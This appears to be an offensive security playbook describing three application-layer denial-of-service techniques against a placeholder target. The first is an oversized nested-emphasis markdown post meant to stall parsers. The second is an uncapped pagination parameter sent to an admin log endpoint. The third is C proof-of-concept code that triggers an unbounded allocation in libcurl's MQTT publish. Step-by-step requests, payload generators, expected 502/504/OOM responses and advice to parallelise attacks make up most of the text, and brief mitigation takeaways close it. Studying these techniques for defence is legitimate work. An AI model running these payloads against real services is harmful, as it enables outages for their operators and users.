# Application-Layer DoS: Parser Exhaustion, Pagination Amplification, Protocol Integer Overflow

## Overview

Three techniques — each exploiting different resource type: CPU (parser), database I/O (SQL), memory allocator (protocol).

## Indicators

- Endpoints accepting rich text/markdown with no server-side size cap
- Pagination params (`per_page`, `limit`, `setPerPage`) enforced only by client UI
- Protocol library integrations where user-controlled size options pass through without bounds checking
- Latency scaling linearly with input size
- 502/503/504/OOM errors only when params exceed UI-visible range

---

## Technique 1: Markdown Parser Resource Exhaustion

**Severity:** High (CVSS ~7.5)

Single ~800,000-char payload → 30-second delay + 502. Parallelizing multiplies impact.

**Why:** Markdown parsers (CommonMark) perform recursive backtracking over nested emphasis/link/code-span tokens — exponential, similar to ReDoS.

**Step 1:** Capture normal post request.

```http
POST /posts HTTP/2
Host: target.example.com
Content-Type: application/x-www-form-urlencoded
Cookie: _session_id=<token>
X-CSRF-Token: <token>

raw=Hello+world&topic_id=1&reply_to_post_number=1
```

**Step 2:** Replace `raw` with ~800K chars.

```python
payload = ("*a**b*" * 133334)  # ~800K chars of nested emphasis
print(len(payload))
```

```http
HTTP/2 502 Bad Gateway
# Arrives after ~30-second delay
```

---

## Technique 2: Uncapped Pagination Parameter Amplification

**Severity:** Medium

Backend passes uncapped value directly into SQL `LIMIT` clause.

```http
GET /admin/logs?setPerPage=100000000000000000 HTTP/1.1
Host: target.example.com
Cookie: admin_session=<token>
```

```
# One or more of:
# HTTP 504 Gateway Timeout
# HTTP 500 Internal Server Error (OOM)
# HTTP 200 with multi-GB response body
# No response (DB OOM-killed)
```

Other param names: `per_page`, `limit`, `page_size`, `count`, `rows`, `num_results`, `pageSize`

---

## Technique 3: MQTT Field Size Integer Overflow

**Severity:** Medium

MQTT max remaining-length: 268,435,455 bytes. libcurl `mqtt_publish` calculates allocation without bounds check:

```c
remaininglength = payloadlen + 2 + topiclen;
/* MISSING: if (payloadlen > 0x0FFFFFFF) return CURLE_BAD_FUNCTION_ARGUMENT; */
pkt = malloc(remaininglength + 1 + encodelen);
/* When payloadlen = 1<<62, overflows or produces exabyte-scale value */
```

```c
CURL *handle = curl_easy_init();
curl_easy_setopt(handle, CURLOPT_URL, "mqtt://target.example.com/topic");
curl_easy_setopt(handle, CURLOPT_POSTFIELDSIZE_LARGE, (curl_off_t)1 << 62);
curl_easy_setopt(handle, CURLOPT_POSTFIELDS, "test");
CURLcode res = curl_easy_perform(handle);
/* CURLE_OUT_OF_MEMORY or ASan allocation-size-too-big abort */
```

---

## Validation

| Tech | Confirm | Exploit | PoC |
|------|---------|---------|-----|
| Parser | 800K payload → ~30s delay + 502 | 3–5 parallel requests → all workers busy | `curl -w "%{time_total}"` — baseline <1s vs payload ~30s |
| Pagination | `setPerPage=100000000000000000` → 504/500 | 1 req/5s → sustained DB I/O | `time curl "…?setPerPage=25"` vs extreme value |
| MQTT | C PoC against test broker → CURLE_OUT_OF_MEMORY | Any service using libcurl MQTT with externally influenced post-field size | ASan stack trace showing `mqtt_publish → malloc` failure |

## Key Takeaways

- Input length limits must be enforced server-side — client UI restrictions trivially bypassed via direct HTTP
- Markdown/rich-text parsers do recursive exponential work on pathological inputs — test any render endpoint with oversized payloads
- Pagination params need `min(value, MAX_PAGE_SIZE)` clamp before any query builder
- Protocol library size fields must validate against protocol maximums before arithmetic — integer overflow in allocation-size calc is reliable crash vector
- Single request often sufficient — rate-limiting alone doesn't mitigate if each request is already destructive
